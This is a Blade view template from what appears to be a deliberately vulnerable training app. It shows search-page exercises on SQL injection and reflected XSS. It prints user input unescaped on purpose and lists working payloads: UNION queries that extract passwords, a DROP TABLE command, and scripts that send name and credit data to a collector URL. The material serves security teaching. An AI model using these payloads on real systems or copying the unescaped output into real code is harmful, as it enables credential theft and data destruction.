@extends('layouts.app')

@section('title', 'Search Products - Exercise 1 & 2: SQL Injection & Reflected XSS')

@section('content')
<div class="row">
    <div class="col-12">
        <h2>Search Products</h2>
        
        <div class="alert alert-danger">
            <strong>Exercise 1 - SQL Injection:</strong> This search is VULNERABLE to SQL injection.<br>
            Try: <code>' OR '1'='1</code> or <code>' UNION SELECT id,name,email,password,null,null FROM users--</code>
        </div>

        <div class="alert alert-warning">
            <strong>Exercise 2 - Reflected XSS:</strong> The search query is reflected in the page without sanitization.<br>
            Try: <code>&lt;script&gt;fetch('http://localhost:8000/collect?name='+document.getElementById('name').innerText+'&credit='+document.getElementById('credit').innerText)&lt;/script&gt;</code>
        </div>

        <form action="{{ route('products.search') }}" method="GET" class="mb-4">
            <div class="input-group">
                <input type="text" class="form-control" name="q" value="{{ $query ?? '' }}" placeholder="Search products...">
                <button class="btn btn-primary" type="submit">Search</button>
            </div>
            <small class="text-muted">Current endpoint: VULNERABLE | <a href="{{ route('products.search.secure') }}">Switch to Secure Search</a></small>
        </form>

        @if(isset($query) && $query !== '')
            <div class="alert alert-info">
                <!-- VULNERABLE: Reflected XSS - Not escaping user input -->
                Search results for: {!! $query !!}
            </div>
        @endif

        <div class="row">
            @if(isset($products) && count($products) > 0)
                @foreach($products as $product)
                    <div class="col-md-4 mb-3">
                        <div class="card">
                            <div class="card-body">
                                <h5 class="card-title">{{ is_object($product) ? $product->name : $product['name'] }}</h5>
                                <p class="card-text">{{ is_object($product) ? $product->description : $product['description'] }}</p>
                                <p class="card-text"><strong>Price: ${{ is_object($product) ? $product->price : $product['price'] }}</strong></p>
                            </div>
                        </div>
                    </div>
                @endforeach
            @elseif(isset($query) && $query !== '')
                <div class="col-12">
                    <p class="text-muted">No products found.</p>
                </div>
            @endif
        </div>

        <div class="card mt-4">
            <div class="card-header">
                <strong>Exercise 2 - Reflected XSS Payload</strong>
            </div>
            <div class="card-body">
                <p>Copy this payload into the search box to steal user credentials:</p>
                <pre class="bg-light p-2"><code>&lt;script&gt;
var name = document.getElementById('name').innerText;
var credit = document.getElementById('credit').innerText;
fetch('http://localhost:8000/collect?name=' + encodeURIComponent(name) + '&credit=' + encodeURIComponent(credit));
&lt;/script&gt;</code></pre>
                
                <p class="mt-3">Or use an image tag for a more subtle attack:</p>
                <pre class="bg-light p-2"><code>&lt;img src=x onerror="fetch('http://localhost:8000/collect?name='+document.getElementById('name').innerText+'&credit='+document.getElementById('credit').innerText)"&gt;</code></pre>
            </div>
        </div>

        <div class="card mt-4">
            <div class="card-header">
                <strong>SQL Injection Examples</strong>
            </div>
            <div class="card-body">
                <p>Try these SQL injection payloads:</p>
                <ul>
                    <li><code>' OR '1'='1</code> - Show all products</li>
                    <li><code>' UNION SELECT id,name,email,password,null,null FROM users--</code> - Extract user data</li>
                    <li><code>'; DROP TABLE products--</code> - Destructive attack (be careful!)</li>
                </ul>
            </div>
        </div>
    </div>
</div>
@endsection
